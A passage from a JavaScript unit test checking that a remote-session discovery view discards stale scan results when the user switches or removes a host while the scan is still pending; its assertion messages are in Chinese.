  assert.equal(pendingDiscovers.length, 1);
  listeners.get('change')({ target: { matches: sel => sel === '[data-rl-host]', value: 'host-b', dataset: {} } });
  assert.equal(view.state().selectedAlias, 'host-b');
  assert.equal(view.state().discover, 'idle');
  pendingDiscovers.shift().resolve({
    ok: true,
    host: 'host-a',
    sessions: [{ sessionId: 'from-host-a', provider: 'codeagent', cwd: '/a', updatedAt: 1735800000000, summary: 'A 主机会话' }],
    availableClis: ['codeagent'],
  });
  await p1;
  assert.equal(view.state().selectedAlias, 'host-b');
  assert.equal(view.state().discover, 'idle', '切主机后旧扫描结果不得覆盖当前主机状态');
  assert.deepEqual(view.state().sessions, [], 'host-b 名下不得串入 host-a 会话');

  // 场景 2：host-b 扫描尚未返回时删除 host-b，旧结果迟到同样必须丢弃
  const p2 = view.discover();
  await Promise.resolve();
  assert.equal(view.state().discover, 'loading');
  assert.equal(pendingDiscovers.length, 1);
  listeners.get('click')({
    detail: 1,
    target: { closest: sel => (sel === '[data-rl-act]' ? { disabled: false, dataset: { rlAct: 'remove-host' } } : null) },
  });
  await new Promise(resolve => setTimeout(resolve, 10));
  assert.equal(view.state().selectedAlias, 'host-a');
  assert.equal(view.state().discover, 'idle');
  pendingDiscovers.shift().resolve({
    ok: true,
    host: 'host-b',
    sessions: [{ sessionId: 'from-host-b', provider: 'codeagent', cwd: '/b', updatedAt: 1735800000000, summary: 'B 主机会话' }],
    availableClis: ['codeagent'],
  });
  await p2;
  assert.equal(view.state().selectedAlias, 'host-a');
  assert.equal(view.state().discover, 'idle', '删主机后旧扫描结果不得回填到剩余主机');
  assert.deepEqual(view.state().sessions, [], 'host-a 名下不得串入已删 host-b 会话');
  view.close();
});
